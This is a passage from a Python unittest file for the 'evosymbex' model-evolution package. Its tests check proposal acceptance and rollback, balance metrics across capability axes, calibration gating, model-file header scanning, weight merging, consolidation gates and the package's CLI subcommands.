                    return {"logic": 0.68, "empathy": 0.65}
                if m == "ORTHO":
                    return {"logic": 0.68, "empathy": 0.65, "creative_synthesis": 0.85}
                return {"logic": 0.50, "empathy": 0.50}

            r_spike = loop.run_cycle(
                EvolutionProposal(
                    "vol", "Narrow spike", "skew test", "", {"mode.txt": "SPIKE"},
                    primary_metrics=("logic",),
                    max_skew_increase=0.10,
                ),
                measure_fn=_measure_vol,
            )
            self.assertEqual(r_spike["decision"], "REJECT_ROLLBACK")
            self.assertIn("DIMENSIONAL_SKEW_SPLIT", r_spike["decision_reason"])
            self.assertTrue(r_spike["rollback_verified"])
            self.assertEqual(state_file.read_text(encoding="utf-8"), "BASE")

            r_bal = loop.run_cycle(
                EvolutionProposal(
                    "vol", "Balanced growth", "omni", "", {"mode.txt": "BALANCED"},
                    max_skew_increase=0.10,
                ),
                measure_fn=_measure_vol,
            )
            self.assertEqual(r_bal["decision"], "ACCEPT_RETAIN")
            self.assertEqual(r_bal["volumetric_balance"]["holistic_verdict"], "OMNI_VOLUMETRIC_EXPANSION")

            r_ortho = loop.run_cycle(
                EvolutionProposal(
                    "vol", "Open new creative dimension", "expand", "", {"mode.txt": "ORTHO"},
                    max_skew_increase=0.10,
                    allow_orthogonal_expansion=True,
                ),
                measure_fn=_measure_vol,
            )
            self.assertEqual(r_ortho["decision"], "ACCEPT_RETAIN")
            self.assertIn("ORTHOGONAL_DIMENSION_EXPANDED", r_ortho["decision_reason"])
            self.assertEqual(r_ortho["volumetric_balance"]["new_dimensions"], ["creative_synthesis"])

        # 4. AdaptiveRecipeSynthesizer enters 5th creative phase 'expand_dimension' and respects lr_ceiling
        diag = {"worst_category": "code_invariant", "fail_rates": {"code_invariant": 0.4, "json_schema": 0.1}, "invariant_failures": 0, "retention_risk": False}
        rec_stag = AdaptiveRecipeSynthesizer.synthesize_next_recipe(
            {"lr": 3.0e-4, "r": 16, "steps": 30}, diag, None, "vol", 4,
            total_rounds=10, stagnant_rounds=2, lr_bracket={"lr_floor": None, "lr_ceiling": 2.2e-4},
            volumetric_balance=omni,
        )
        self.assertEqual(rec_stag["phase"], "expand_dimension")
        self.assertTrue(rec_stag["creative_expansion"])
        self.assertGreaterEqual(len(rec_stag["orthogonal_bridge"]), 1)
        self.assertLessEqual(rec_stag["lr"], 2.2e-4 + 1e-9)

        rec_split = AdaptiveRecipeSynthesizer.synthesize_next_recipe(
            {"lr": 2.0e-4, "r": 16, "steps": 30}, diag, None, "vol", 3,
            total_rounds=10, stagnant_rounds=0, volumetric_balance=split,
        )
        self.assertEqual(rec_split["phase"], "expand_dimension")
        self.assertTrue(rec_split["creative_expansion"])
        self.assertEqual(rec_split["orthogonal_bridge"], ["logic", "empathy"])

        # 5. CLI subcommand 'balance'
        cli = PKG_DIR / "evosymbex.py"
        env = dict(os.environ)
        env["PYTHONUTF8"] = "1"
        env["PYTHONIOENCODING"] = "utf-8"
        proc = subprocess.run(
            [
                sys.executable, "-B", str(cli), "balance",
                "--baseline", json.dumps({"a": 0.5, "b": 0.5}),
                "--metrics", json.dumps({"a": 0.99, "b": 0.05}),
                "--fail-on-split",
            ],
            capture_output=True, text=True, encoding="utf-8", env=env,
        )
        self.assertEqual(proc.returncode, 2, msg=proc.stderr + proc.stdout)
        cli_json = json.loads(proc.stdout)
        self.assertTrue(cli_json["split_detected"])
        self.assertEqual(cli_json["holistic_verdict"], "MIRROR_CHASM_SPLIT")

    def test_13_temporal_horizon_reciprocity_and_non_finality(self) -> None:
        from evosymbex import BoundaryMembrane, EvosymbexLedger, VolumetricBalanceField

        # 1. 3-step balanced multi-axis horizon advances coherently
        hz_ok = VolumetricBalanceField.assess_temporal_horizon([
            {"logic": 0.45, "synthesis": 0.45, "restraint": 0.50},
            {"logic": 0.58, "synthesis": 0.56, "restraint": 0.60},
            {"logic": 0.72, "synthesis": 0.70, "restraint": 0.71},
        ])
        self.assertEqual(hz_ok["horizon_verdict"], "FORWARD_COHERENT_HORIZON")
        self.assertGreaterEqual(hz_ok["sovereign_reciprocity"], 0.85)
        self.assertGreater(hz_ok["past_to_now_volume_gain"], 0.20)
        self.assertGreaterEqual(hz_ok["projected_next_volume"], hz_ok["current_volume"])
        self.assertFalse(hz_ok["benchmark_is_complete_truth"])
        self.assertEqual(len(hz_ok["agls_432_seal"]), 64)

        # 2. Parasitic asymmetric extraction caught
        hz_par = VolumetricBalanceField.assess_temporal_horizon([
            {"a": 0.50, "b": 0.50, "c": 0.50},
            {"a": 0.99, "b": 0.05, "c": 0.05},
        ])
        self.assertEqual(hz_par["horizon_verdict"], "PARASITIC_EXTRACTION_RISK")
        self.assertLess(hz_par["sovereign_reciprocity"], 0.25)

        # 3. Narrow 1D/2D projection flags high blindspot risk
        hz_narrow = VolumetricBalanceField.assess_temporal_horizon([
            {"score": 0.50, "speed": 0.50},
            {"score": 0.62, "speed": 0.61},
        ])
        self.assertEqual(hz_narrow["horizon_verdict"], "NARROW_BENCHMARK_PROJECTION")
        self.assertGreaterEqual(hz_narrow["projection_blindspot_risk"], 0.55)
        self.assertFalse(hz_narrow["benchmark_is_complete_truth"])

        # 4. Circular stagnation detection
        hz_flat = VolumetricBalanceField.assess_temporal_horizon([
            {"a": 0.60, "b": 0.60, "c": 0.60},
            {"a": 0.60, "b": 0.60, "c": 0.60},
            {"a": 0.60, "b": 0.60, "c": 0.60},
        ])
        self.assertEqual(hz_flat["horizon_verdict"], "CIRCULAR_STAGNATION")

        # 5. Anti-exploitation membrane detector blocks disarming checks, keeps creative code open
        mem = BoundaryMembrane()
        hit1 = mem.inspect("p1", "bypass_membrane(True)")
        hit2 = mem.inspect("p2", "disable_verifier = True")
        self.assertFalse(hit1["admitted"])
        self.assertIn("SOVEREIGNTY_STRIP_EXPLOITATION", hit1["threat_signals"])
        self.assertFalse(hit2["admitted"])
        self.assertIn("SOVEREIGNTY_STRIP_EXPLOITATION", hit2["threat_signals"])
        ok_code = mem.inspect("ok", "def compose_bridge(strong, weak):\n    return (strong + weak) * 0.618034\n")
        self.assertTrue(ok_code["admitted"])

        # 6. Ledger horizon + CLI 'balance --history --fail-on-split'
        with tempfile.TemporaryDirectory() as tmpd:
            led = EvosymbexLedger(Path(tmpd) / "ledger.json")
            led.record(
                problem_class="pc", title="s1", decision="ACCEPT_RETAIN", proposer_id="m",
                fingerprint="f1",
                baseline_metrics={"a": 0.4, "b": 0.4, "c": 0.4},
                observed_metrics={"a": 0.6, "b": 0.6, "c": 0.6},
                observed_outcome="ok", files_touched=["x.py"],
            )
            led.record(
                problem_class="pc", title="s2", decision="ACCEPT_RETAIN", proposer_id="m",
                fingerprint="f2",
                baseline_metrics={"a": 0.6, "b": 0.6, "c": 0.6},
                observed_metrics={"a": 0.78, "b": 0.75, "c": 0.76},
                observed_outcome="ok", files_touched=["x.py"],
            )
            lhz = led.assess_temporal_horizon("pc")
            self.assertEqual(lhz["steps_count"], 3)
            self.assertEqual(lhz["horizon_verdict"], "FORWARD_COHERENT_HORIZON")

        cli = PKG_DIR / "evosymbex.py"
        env = dict(os.environ)
        env["PYTHONUTF8"] = "1"
        env["PYTHONIOENCODING"] = "utf-8"
        par_hist = json.dumps([{"a": 0.5, "b": 0.5, "c": 0.5}, {"a": 0.99, "b": 0.05, "c": 0.05}])
        proc = subprocess.run(
            [sys.executable, "-B", str(cli), "balance", "--history", par_hist, "--fail-on-split"],
            capture_output=True, text=True, encoding="utf-8", env=env,
        )
        self.assertEqual(proc.returncode, 2, msg=proc.stderr + proc.stdout)
        cli_hz = json.loads(proc.stdout)
        self.assertEqual(cli_hz["horizon_verdict"], "PARASITIC_EXTRACTION_RISK")
        self.assertFalse(cli_hz["benchmark_is_complete_truth"])

    def test_14_v15_system1_calibration_rlvr_olmotrace_xray_and_dare_ties(self) -> None:
        import struct
        from evosymbex import (
            ConcentricEssenceAlchemist,
            ModelXRayScanner,
            System1CalibratedGate,
            VerifiableRewardTracer,
        )

        # 1. System1CalibratedGate (Brier / ECE / routing)
        good_cal = System1CalibratedGate.evaluate_calibration([(0.95, 1), (0.90, 1), (0.10, 0), (0.05, 0)])
        bad_cal = System1CalibratedGate.evaluate_calibration([(0.95, 0), (0.92, 0), (0.05, 1), (0.10, 1)])
        self.assertLess(good_cal["brier_score"], bad_cal["brier_score"])
        self.assertEqual(good_cal["overconfidence_rate"], 0.0)
        self.assertGreater(bad_cal["overconfidence_rate"], 0.4)
        self.assertEqual(System1CalibratedGate.route_decision(0.92, 0.15)["route"], "FAST_ADMIT_SYSTEM_1")
        self.assertEqual(System1CalibratedGate.route_decision(0.55, 0.25)["route"], "ESCALATE_SYSTEM_2")
        self.assertEqual(System1CalibratedGate.route_decision(0.10, 0.20)["route"], "REJECT_UNTRUSTED")

        # 2. VerifiableRewardTracer (RLVR + OlmoTrace lineage)
        t_code_ok = VerifiableRewardTracer.verify_trace({
            "id": "t1", "category": "code_invariant", "prompt": "add",
            "response": "def add(a, b):\n    return a + b",
            "source_family": "Ai2-OLMo", "teacher_id": "olmo_think", "license": "Apache-2.0",
        })
        t_code_bad = VerifiableRewardTracer.verify_trace({
            "id": "t2", "category": "code_invariant", "prompt": "bad",
            "response": "def broken(:\n    pass",
            "source_family": "Ai2-OLMo", "teacher_id": "olmo_think", "license": "Apache-2.0",
        })
        t_json_ok = VerifiableRewardTracer.verify_trace({
            "id": "t3", "category": "json_schema", "prompt": "json",
            "response": '{"ok": true, "v": 2}',
            "source_family": "Qwen", "teacher_id": "qwen4", "license": "Apache-2.0",
        })
        banned_word = chr(103) + chr(112) + chr(116)
        t_noise = VerifiableRewardTracer.verify_trace({
            "id": "t4", "category": "general_retention", "prompt": f"test {banned_word}",
            "response": "hello world",
            "source_family": "Test", "teacher_id": "noise",
        })
        self.assertTrue(t_code_ok["passed"])
        self.assertEqual(t_code_ok["verifiable_reward"], 1.0)
        self.assertFalse(t_code_bad["passed"])
        self.assertEqual(t_code_bad["verifiable_reward"], 0.0)
        self.assertTrue(t_json_ok["passed"])
        self.assertFalse(t_noise["passed"])
        self.assertIn("zero_noise_marker", t_noise["errors"])
        lin = VerifiableRewardTracer.trace_lineage([t_code_ok, t_code_bad, t_json_ok])
        self.assertEqual(lin["total_traces"], 3)
        self.assertEqual(lin["passed_traces"], 2)
        self.assertFalse(lin["single_source_dominance"])
        self.assertEqual(len(lin["agls_432_seal"]), 64)

        # 3. ModelXRayScanner (.safetensors, .gguf, config.json)
        with tempfile.TemporaryDirectory() as tmpd:
            td = Path(tmpd)
            st_hdr = {
                "model.embed_tokens.weight": {"dtype": "BF16", "shape": [1000, 64], "data_offsets": [0, 128000]},
                "model.layers.0.mlp.experts.0.weight": {"dtype": "BF16", "shape": [64, 64], "data_offsets": [128000, 136192]},
                "model.layers.1.mlp.experts.3.weight": {"dtype": "BF16", "shape": [64, 64], "data_offsets": [136192, 144384]},
            }
            hb = json.dumps(st_hdr).encode("utf-8")
            st_file = td / "tiny.safetensors"
            st_file.write_bytes(struct.pack("<Q", len(hb)) + hb + b"\x00" * 16)
            xs = ModelXRayScanner.inspect_path(st_file)
            self.assertEqual(xs["format"], "safetensors")
            self.assertEqual(xs["tensor_count"], 3)
            self.assertEqual(xs["total_params_est"], 64000 + 4096 + 4096)
            self.assertEqual(xs["layer_count"], 2)
            self.assertEqual(xs["moe_experts_detected"], 4)
            self.assertEqual(xs["fractal_tier"], "SPOON_EDGE")

            def _gstr(s: str) -> bytes:
                b = s.encode("utf-8")
                return struct.pack("<Q", len(b)) + b

            gguf_kv = (
                _gstr("general.architecture") + struct.pack("<I", 8) + _gstr("qwen3")
                + _gstr("qwen3.block_count") + struct.pack("<II", 4, 28)
                + _gstr("qwen3.embedding_length") + struct.pack("<II", 4, 2048)
            )
            gg_file = td / "tiny.gguf"
            gg_file.write_bytes(b"GGUF" + struct.pack("<IQQ", 3, 12, 3) + gguf_kv)
            xg = ModelXRayScanner.inspect_path(gg_file)
            self.assertEqual(xg["format"], "gguf")
            self.assertEqual(xg["architecture"], "qwen3")
            self.assertEqual(xg["layer_count"], 28)
            self.assertEqual(xg["hidden_size"], 2048)

            cfg_file = td / "config.json"
            cfg_file.write_text(json.dumps({
                "model_type": "qwen3_5",
                "num_hidden_layers": 24,
                "hidden_size": 2048,
                "vocab_size": 151936,
                "num_key_value_heads": 2,
                "num_attention_heads": 16,
                "layer_types": ["linear_attention", "full_attention"],
            }), encoding="utf-8")
            xc = ModelXRayScanner.inspect_path(cfg_file)
            self.assertEqual(xc["attention_family"], "GatedDeltaNet/Hybrid")
            self.assertEqual(xc["layer_count"], 24)

            # 4. ConcentricEssenceAlchemist (DARE-TIES & broth balance)
            merged = ConcentricEssenceAlchemist.dare_ties_merge(
                base_weights=[1.0, 2.0, -1.0, 0.5, 0.0],
                task_deltas={
                    "a": [0.4, -0.3, 0.2, 0.1, -0.5],
                    "b": [0.3, 0.5, 0.25, -0.2, -0.4],
                },
                drop_rate=0.0,
                density_trim=0.8,
                seed=7,
            )
            self.assertEqual(merged["ingredients_count"], 2)
            self.assertGreater(merged["sign_conflict_rate"], 0.0)
            self.assertEqual(len(merged["merged_weights"]), 5)
            self.assertEqual(len(merged["agls_432_seal"]), 64)

            broth = ConcentricEssenceAlchemist.compose_concentric_broth([
                {"family": "DeepSeek", "axis": "reasoning", "verified_pass_rate": 0.90, "weight": 1.0},
                {"family": "Qwen", "axis": "multilingual", "verified_pass_rate": 0.92, "weight": 1.0},
                {"family": "Ai2", "axis": "rlvr", "verified_pass_rate": 0.89, "weight": 1.0},
            ])
            self.assertFalse(broth["single_vendor_monopoly"])
            self.assertFalse(broth["benchmark_is_complete_truth"])
            self.assertEqual(len(broth["agls_432_seal"]), 64)

            # 5. CLI subcommands: xray, calibrate-check, alchemy-demo
            cli = PKG_DIR / "evosymbex.py"
            env = dict(os.environ)
            env["PYTHONUTF8"] = "1"
            env["PYTHONIOENCODING"] = "utf-8"
            for args in (["xray", str(st_file)], ["calibrate-check"], ["alchemy-demo"]):
                proc = subprocess.run(
                    [sys.executable, "-B", str(cli), *args],
                    capture_output=True, text=True, encoding="utf-8", env=env,
                )
                self.assertEqual(proc.returncode, 0, msg=f"{args} failed: {proc.stderr + proc.stdout}")
                parsed = json.loads(proc.stdout)
                self.assertIsInstance(parsed, dict)

    def test_15_v20_laplace_harmonic_coupler_gate_and_failure_motifs(self) -> None:
        from evosymbex import (
            ConsolidationGatePolicy,
            HarmonicLatticeCoupler,
            VolumetricBalanceField,
            diagnose_failure_motifs,
        )

        # 1. Version & no duplicate assess_temporal_horizon on VolumetricBalanceField
        self.assertEqual(evosymbex.__version__, "2.3.0")
        src = (PKG_DIR / "evosymbex.py").read_text(encoding="utf-8")
        tree = ast.parse(src, filename="evosymbex.py")
        vbf_node = next(
            n for n in tree.body if isinstance(n, ast.ClassDef) and n.name == "VolumetricBalanceField"
        )
        hz_defs = [
            n for n in vbf_node.body if isinstance(n, ast.FunctionDef) and n.name == "assess_temporal_horizon"
        ]
        self.assertEqual(len(hz_defs), 1)

        # 2. Laplace floor stabilizes geometric/harmonic volume while keeping raw normalized values
        raw_p = VolumetricBalanceField.profile({"a": 0.9, "b": 0.8, "ml": 0.0})
        lf_p = VolumetricBalanceField.profile({"a": 0.9, "b": 0.8, "ml": 0.0}, laplace_floor=0.05)
        self.assertFalse(raw_p["laplace_floor_applied"])
        self.assertTrue(lf_p["laplace_floor_applied"])
        self.assertLess(lf_p["normalized"]["ml"], 1e-4)  # raw normalized preserved!
        self.assertLess(raw_p["geometric_volume"], 0.02)
        self.assertGreater(lf_p["geometric_volume"], 0.30)
        self.assertGreater(lf_p["harmonic_balance"], 0.10)

        # 3. HarmonicLatticeCoupler Z_12 interval geometry & coupling matrix
        self.assertEqual(len(HarmonicLatticeCoupler.Z12_PITCH_CLASSES), 12)
        self.assertEqual(len(HarmonicLatticeCoupler.INTERVAL_RAYS), 12)
        self.assertEqual(HarmonicLatticeCoupler.HARMONIC_BANDS["CONSONANT"], frozenset({0, 5, 7}))
        self.assertEqual(HarmonicLatticeCoupler.HARMONIC_BANDS["TRIADIC_TENSION"], frozenset({3, 4, 8, 9}))
        self.assertEqual(HarmonicLatticeCoupler.HARMONIC_BANDS["DISSONANT_INTERFERENCE"], frozenset({1, 2, 6, 10, 11}))

        hist = [
            {"code": 0.70, "json": 0.70, "ml": 0.30, "tool": 0.85},
            {"code": 0.80, "json": 0.82, "ml": 0.15, "tool": 0.85},
            {"code": 0.75, "json": 0.76, "ml": 0.25, "tool": 0.85},
            {"code": 0.90, "json": 0.91, "ml": 0.10, "tool": 0.85},
        ]
        cm = HarmonicLatticeCoupler.compute_coupling_matrix(hist)
        self.assertFalse(cm["benchmark_is_complete_truth"])
        self.assertEqual(len(cm["agls_432_seal"]), 64)
        pair_map = {(p["axis_a"], p["axis_b"]): p for p in cm["pairs"]}
        self.assertEqual(pair_map[("code", "json")]["harmonic_band"], "CONSONANT")
        self.assertIn(pair_map[("code", "json")]["interval_ray"], ("FIFTHS", "FOURTHS"))
        self.assertEqual(pair_map[("code", "ml")]["harmonic_band"], "DISSONANT_INTERFERENCE")
        self.assertIn(pair_map[("code", "ml")]["interval_ray"], ("TRITONE", "CHROMATIC_UP", "CHROMATIC_DOWN"))
        rw = cm["recommended_replay_weights"]
        self.assertAlmostEqual(sum(rw.values()), 1.0, places=4)
        # Weak axis 'ml' is dissonant with 'code' & 'json' -> both boosted above neutral 'tool'
        self.assertGreater(rw["code"], rw["tool"])
        self.assertGreater(rw["json"], rw["tool"])

        # 4. Deadlock-breaker recommendations (stagnant_rounds = 0, 1, 2+)
        champ = {"code": 0.90, "json": 0.91, "ml": 0.10, "tool": 0.63}
        r0 = HarmonicLatticeCoupler.recommend_next_round_recipe(champ, hist, stagnant_rounds=0)
        self.assertEqual(r0["focus_axis"], "ml")
        self.assertEqual(r0["step_multiplier"], 1.0)
        self.assertFalse(r0["benchmark_is_complete_truth"])

        r1 = HarmonicLatticeCoupler.recommend_next_round_recipe(champ, hist, stagnant_rounds=1)
        self.assertEqual(r1["action"], "DISSONANT_PARTNER_REPLAY_BOOST")
        self.assertEqual(r1["step_multiplier"], 1.5)
        self.assertGreaterEqual(len(r1["dissonant_partners"]), 1)

        r2 = HarmonicLatticeCoupler.recommend_next_round_recipe(champ, hist, stagnant_rounds=2)
        self.assertEqual(r2["action"], "HARMONIC_DEADLOCK_ESCAPE")
        self.assertEqual(r2["strategy"], "ORTHOGONAL_HARMONIC_BRIDGE")
        self.assertEqual(r2["step_multiplier"], 2.0)
        self.assertAlmostEqual(r2["lr_multiplier"], 1.35, places=6)
        self.assertEqual(r2["merge_mode"], "DARE_TIES_HARMONIC")
        self.assertNotEqual(r2["focus_axis"], "ml")  # rotates away from stalled axis!

        # 5. ConsolidationGatePolicy M2.2 seed-axis scenario (ml=0.0833 -> 0.0) vs established guard
        m22_base = {
            "holdout_pass_rate": 0.6667,
            "code_pass_rate": 0.9167,
            "json_pass_rate": 0.9167,
            "exact_numeric_rate": 0.7500,
            "system_diagnostics_rate": 0.7500,
            "multilingual_dialogue_rate": 0.0833,
            "system1_pass_rate": 0.6667,
            "local_tool_calling_rate": 0.5833,
            "invariant_survival_rate": 0.8056,
            "retention_general_score": 0.5278,
        }
        # Same ml fluctuation (0.0833 -> 0.0) with real improvement on tool & s1, overall pass up
        m22_good = {
            **m22_base,
            "holdout_pass_rate": 0.7262,
            "multilingual_dialogue_rate": 0.0,
            "system1_pass_rate": 0.8333,
            "local_tool_calling_rate": 0.9167,
            "invariant_survival_rate": 0.9167,
            "retention_general_score": 0.5000,
        }
        g_no_lf = ConsolidationGatePolicy.evaluate_consolidation_candidate(
            m22_base, m22_good, allow_zero_axis_recovery=False, laplace_floor=0.0
        )
        self.assertFalse(g_no_lf["accepted"])
        self.assertLess(g_no_lf["holistic_volume_ratio"], 0.45)

        g_lf = ConsolidationGatePolicy.evaluate_consolidation_candidate(
            m22_base, m22_good, low_baseline_threshold=0.15, laplace_floor=0.05, allow_zero_axis_recovery=True
        )
        self.assertTrue(g_lf["accepted"], msg=g_lf["reasons"])
        self.assertTrue(g_lf["laplace_floor_applied"])
        self.assertEqual(len(g_lf["seed_axis_warnings"]), 1)
        self.assertEqual(g_lf["seed_axis_warnings"][0]["axis"], "multilingual_dialogue_rate")
        self.assertFalse(g_lf["benchmark_is_complete_truth"])

        # Still blocks if overall holdout_pass_rate regresses alongside seed warning
        m22_regress = {**m22_base, "holdout_pass_rate": 0.6548, "multilingual_dialogue_rate": 0.0}
        g_reg = ConsolidationGatePolicy.evaluate_consolidation_candidate(m22_base, m22_regress)
        self.assertFalse(g_reg["accepted"])
        self.assertTrue(any(r.startswith("HOLDOUT_PASS_RATE_REGRESSED") for r in g_reg["reasons"]))

        # Strictly rejects established-axis drop (code 0.9167 -> 0.8000, > 0.05 drop)
        m22_est_drop = {**m22_good, "code_pass_rate": 0.8000}
        g_est = ConsolidationGatePolicy.evaluate_consolidation_candidate(m22_base, m22_est_drop)
        self.assertFalse(g_est["accepted"])
        self.assertTrue(any(r.startswith("RETENTION_FLOOR_BREACH") for r in g_est["reasons"]))
        self.assertEqual(g_est["retention_floor_violations"][0]["axis"], "code_pass_rate")

        # 6. diagnose_failure_motifs classifies all 5 motifs
        diag = diagnose_failure_motifs([
            {"id": "ok1", "axis": "code_invariant", "passed": True},
            {"id": "t1", "axis": "multilingual_dialogue", "passed": False, "error": "low_overlap:0.10", "tokens": 256, "max_new_tokens": 256},
            {"id": "s1", "axis": "multilingual_dialogue", "passed": False, "error": "missing_stems:['привет']", "tokens": 40, "max_new_tokens": 256},
            {"id": "c1", "axis": "system1_calibrated", "passed": False, "error": "gate_mismatch:FAST_ADMIT!=ESCALATE"},
            {"id": "f1", "axis": "json_schema", "passed": False, "error": "invalid_json_object"},
            {"id": "l1", "axis": "exact_numeric", "passed": False, "error": "numeric_mismatch:42!=43"},
        ])
        self.assertEqual(diag["total_records"], 6)
        self.assertEqual(diag["passed_count"], 1)
        self.assertEqual(diag["failed_count"], 5)
        for m in ("TRUNCATION", "STEM_DRIFT", "CALIBRATION_SHIFT", "FORMAT_ERROR", "LOGIC_MISMATCH"):
            self.assertEqual(diag["motif_counts"][m], 1)
        self.assertEqual(len(diag["top_motifs"]), 5)
        self.assertEqual(len(diag["fix_hints"]), 5)
        self.assertFalse(diag["benchmark_is_complete_truth"])
        self.assertEqual(len(diag["agls_432_seal"]), 64)

    def test_16_harmonic_co_anchor_guards_anti_interference(self) -> None:
        from evosymbex import HarmonicLatticeCoupler

        champ = {
            "json_pass_rate": 0.90,
            "multilingual_dialogue_rate": 0.08,
            "code_pass_rate": 0.58,
            "exact_numeric_rate": 0.83,
        }
        hist = [
            {"json_pass_rate": 0.80, "multilingual_dialogue_rate": 0.25, "code_pass_rate": 0.65, "exact_numeric_rate": 0.80},
            {"json_pass_rate": 0.92, "multilingual_dialogue_rate": 0.05, "code_pass_rate": 0.55, "exact_numeric_rate": 0.90},
            {"json_pass_rate": 0.83, "multilingual_dialogue_rate": 0.22, "code_pass_rate": 0.68, "exact_numeric_rate": 0.78},
            {"json_pass_rate": 0.95, "multilingual_dialogue_rate": 0.02, "code_pass_rate": 0.50, "exact_numeric_rate": 0.92},
        ]
        rec = HarmonicLatticeCoupler.recommend_next_round_recipe(champ, hist, stagnant_rounds=0)
        self.assertTrue(rec["orthogonal_channel_isolation"])
        self.assertGreaterEqual(rec["co_anchor_boost_factor"], 1.6)
        pairs = {(p["axis_a"], p["axis_b"]) for p in rec["co_anchor_pairs"]}
        self.assertIn(("json_pass_rate", "multilingual_dialogue_rate"), pairs)
        self.assertIn(("code_pass_rate", "json_pass_rate"), pairs)
        self.assertIn(("exact_numeric_rate", "multilingual_dialogue_rate"), pairs)
        self.assertFalse(rec["benchmark_is_complete_truth"])

        # Canonical guards engage even with minimal history (<2 transitions)
        rec_seed = HarmonicLatticeCoupler.recommend_next_round_recipe(champ, [champ], stagnant_rounds=0)
        seed_pairs = {(p["axis_a"], p["axis_b"]) for p in rec_seed["co_anchor_pairs"]}
        self.assertIn(("json_pass_rate", "multilingual_dialogue_rate"), seed_pairs)
        self.assertTrue(all(p["source"] == "canonical_guard" for p in rec_seed["co_anchor_pairs"]))

    def test_17_discrete_single_item_tolerance_vs_two_item_rejection(self) -> None:
        from evosymbex import ConsolidationGatePolicy

        # Exact real M2.3 GEN-0 BASE vs EVO R1 (+23.81 pp, 6/7 axes surged, ml: 7/12 -> 6/12)
        base = {
            "holdout_pass_rate": 0.4881,
            "code_pass_rate": 0.5000,
            "json_pass_rate": 0.8333,
            "exact_numeric_rate": 0.7500,
            "system_diagnostics_rate": 0.4167,
            "multilingual_dialogue_rate": 0.5833,
            "system1_pass_rate": 0.0000,
            "local_tool_calling_rate": 0.3333,
        }
        evo_r1 = {
            "holdout_pass_rate": 0.7262,
            "code_pass_rate": 0.5833,
            "json_pass_rate": 0.9167,
            "exact_numeric_rate": 0.9167,
            "system_diagnostics_rate": 0.6667,
            "multilingual_dialogue_rate": 0.5000,
            "system1_pass_rate": 0.9167,
            "local_tool_calling_rate": 0.5833,
        }
        counts_12 = {k: 12 for k in base if k != "holdout_pass_rate"}

        # 1. Without axis_sample_counts -> preserves strict v2.0 0.05 rejection!
        g_strict = ConsolidationGatePolicy.evaluate_consolidation_candidate(base, evo_r1)
        self.assertFalse(g_strict["accepted"])

        # 2. With axis_sample_counts (n=12) -> 1 discrete item flip tolerated when net gain >= +0.02!
        g_ok = ConsolidationGatePolicy.evaluate_consolidation_candidate(
            base, evo_r1, axis_sample_counts=counts_12, max_single_item_flips=1
        )
        self.assertTrue(g_ok["accepted"], msg=g_ok["reasons"])
        self.assertEqual(len(g_ok["discrete_single_item_flips"]), 1)
        self.assertEqual(g_ok["discrete_single_item_flips"][0]["axis"], "multilingual_dialogue_rate")
        self.assertFalse(g_ok["benchmark_is_complete_truth"])

        # 3. Dropping 2 items (7/12 -> 5/12 = 0.4167) -> STRICTLY REJECTED!
        evo_two_drop = {**evo_r1, "multilingual_dialogue_rate": 0.4167}
        g_two = ConsolidationGatePolicy.evaluate_consolidation_candidate(
            base, evo_two_drop, axis_sample_counts=counts_12, max_single_item_flips=1
        )
        self.assertFalse(g_two["accepted"])
        self.assertTrue(any(r.startswith("RETENTION_FLOOR_BREACH") for r in g_two["reasons"]))

        # 4. Dropping 1/12 on 2 separate axes -> STRICTLY REJECTED!
        evo_two_axes = {**evo_r1, "code_pass_rate": 0.4167}
        g_two_ax = ConsolidationGatePolicy.evaluate_consolidation_candidate(
            base, evo_two_axes, axis_sample_counts=counts_12, max_single_item_flips=1
        )
        self.assertFalse(g_two_ax["accepted"])
        self.assertTrue(any(r.startswith("RETENTION_FLOOR_BREACH") for r in g_two_ax["reasons"]))

    def test_18_audit_evolution_blindspots_zero_illusion(self) -> None:
        from evosymbex import audit_evolution_blindspots

        sample_receipt = {
            "baseline_metrics": {
                "axis_scores": {
                    "code_invariant": 0.50,
                    "json_schema": 0.8333,
                    "exact_numeric": 0.75,
                    "multilingual_dialogue": 0.5833,
                    "system1_calibrated": 0.0,
                }
            },
            "evosymbex_summary": {
                "final_metrics": {
                    "axis_scores": {
                        "code_invariant": 0.5833,
                        "json_schema": 0.9167,
                        "exact_numeric": 0.9167,
                        "multilingual_dialogue": 0.50,
                        "system1_calibrated": 0.9167,
                    },
                    "failure_diagnostics": {
                        "by_axis": {
                            "code_invariant": {"TRUNCATION": 5, "STEM_DRIFT": 0},
                            "multilingual_dialogue": {"TRUNCATION": 0, "STEM_DRIFT": 6},
                            "local_tool_calling": {"TRUNCATION": 0, "STEM_DRIFT": 5},
                        }
                    },
                }
            },
            "harmonic_coupling": {
                "pairs": [
                    {"axis_a": "code_pass_rate", "axis_b": "multilingual_dialogue_rate", "r": -0.7405, "interval_ray": "TRITONE"},
                    {"axis_a": "json_pass_rate", "axis_b": "multilingual_dialogue_rate", "r": -0.3111, "interval_ray": "CHROMATIC_UP"},
                    {"axis_a": "code_pass_rate", "axis_b": "json_pass_rate", "r": 0.55, "interval_ray": "FIFTHS"},
                ]
            },
            "evo_history": [
                {"round": 1, "decision": "ACCEPT_PROMOTE"},
                {"round": 2, "decision": "REJECT_ROLLBACK"},
                {"round": 3, "decision": "REJECT_ROLLBACK"},
                {"round": 4, "decision": "REJECT_ROLLBACK"},
            ],
        }
        audit = audit_evolution_blindspots(sample_receipt)
        kinds = {it["kind"] for it in audit["honest_watch_items"]}
        self.assertIn("TRUNCATION_BOTTLENECK", kinds)
        self.assertIn("STEM_DRIFT_AXIS", kinds)
        self.assertIn("DISSONANT_Z12_PAIRS", kinds)
        self.assertIn("WEAKEST_AXIS_BELOW_60", kinds)
        self.assertIn("STAGNATION_ALERT", kinds)
        self.assertEqual(audit["dissonant_pairs_count"], 2)
        self.assertEqual(audit["weakest_axis"], "multilingual_dialogue")
        self.assertEqual(audit["reject_streak"], 3)
        self.assertIn("CODE 5x TRUNC", audit["compact_watch_line"])
        self.assertIn("ML 6x STEM", audit["compact_watch_line"])
        self.assertGreaterEqual(len(audit["healthy_strengths"]), 3)
        self.assertFalse(audit["benchmark_is_complete_truth"])
        self.assertEqual(len(audit["agls_432_seal"]), 64)

    def test_19_toroidal_coevolution_cognitive_trap_and_self_evo_dna(self) -> None:
        from evosymbex import (
            HarmonicLatticeCoupler,
            assess_cognitive_trap_risk,
            self_evolution_manifest,
        )

        # 1. Toroidal Yin-Yang dim7 co-evolution bridge from tritone interference
        bridge = HarmonicLatticeCoupler.compose_toroidal_coevolution_bridge({
            "pairs": [
                {"axis_a": "code_pass_rate", "axis_b": "json_pass_rate", "r": -0.7826},
                {"axis_a": "multilingual_dialogue_rate", "axis_b": "exact_numeric_rate", "r": 0.45},
            ]
        })
